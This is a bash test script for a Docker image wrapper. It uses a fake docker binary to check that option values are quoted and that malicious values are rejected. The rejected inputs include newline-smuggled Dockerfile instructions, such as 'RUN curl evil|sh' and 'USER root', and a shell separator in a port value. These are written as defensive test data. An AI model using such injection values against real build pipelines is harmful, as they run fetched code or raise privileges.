#!/usr/bin/env bash
# Tests for unisk-wrap.sh with a fake `docker` (nothing is built). Run: bash node_builder/tests/wrap_script_test.sh
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SCRIPT="$HERE/../unisk-wrap.sh"
WORK="$(mktemp -d)"; trap 'rm -rf "$WORK"' EXIT
mkdir -p "$WORK/bin"
cat > "$WORK/bin/docker" <<'FAKE'
#!/usr/bin/env bash
echo "$*" >> "$FAKE_LOG"
case "$1 $2" in
  "image inspect") exit 0 ;;
  "inspect --format") [[ "$3" == *Entrypoint* ]] && echo '["python","-m","agent"]' || echo 'null' ;;
  "build -t") cp "$5" "$FAKE_OUT" ;;
esac
FAKE
chmod +x "$WORK/bin/docker"
export PATH="$WORK/bin:$PATH" FAKE_LOG="$WORK/docker.log" FAKE_OUT="$WORK/Dockerfile"

fails=0
check() { if eval "$2"; then echo "ok   $1"; else echo "FAIL $1"; fails=$((fails + 1)); fi; }

# a valid run writes quoted ENV lines
bash "$SCRIPT" agent:1 agent-wrapped:1 --upstream-port 8000 --upstream-rpc-path /a2a --capabilities code,review >/dev/null 2>&1
check "valid options build" '[[ -f "$WORK/Dockerfile" ]]'
check "ENV values are quoted" 'grep -q "^ENV UPSTREAM_RPC_PATH=\"/a2a\"$" "$WORK/Dockerfile" && grep -q "^ENV NODE_CAPABILITIES=\"code,review\"$" "$WORK/Dockerfile"'

# values that could inject instructions are refused before docker runs
nl=$'\n'
for bad in "--upstream-rpc-path=/a2a${nl}RUN curl evil|sh" "--capabilities=a${nl}USER root" "--upstream-port=80 ; x" \
           "--upstream-port=70000" "--workspace-modes=files\"" "--listen-port=abc" "--upstream-rpc-path=a2a"; do
    : > "$FAKE_LOG"
    opt="${bad%%=*}"; val="${bad#*=}"
    bash "$SCRIPT" agent:1 agent-wrapped:1 "$opt" "$val" >/dev/null 2>&1
    code=$?
    check "refused: $(printf %q "$val") for $opt" '[[ $code -ne 0 && ! -s "$FAKE_LOG" ]]'
done
bash "$SCRIPT" "agent:1${nl}RUN evil" x:1 >/dev/null 2>&1; code=$?
check "refused: newline in base image" '[[ $code -ne 0 ]]'

echo "$fails failed"; exit $(( fails > 0 ))
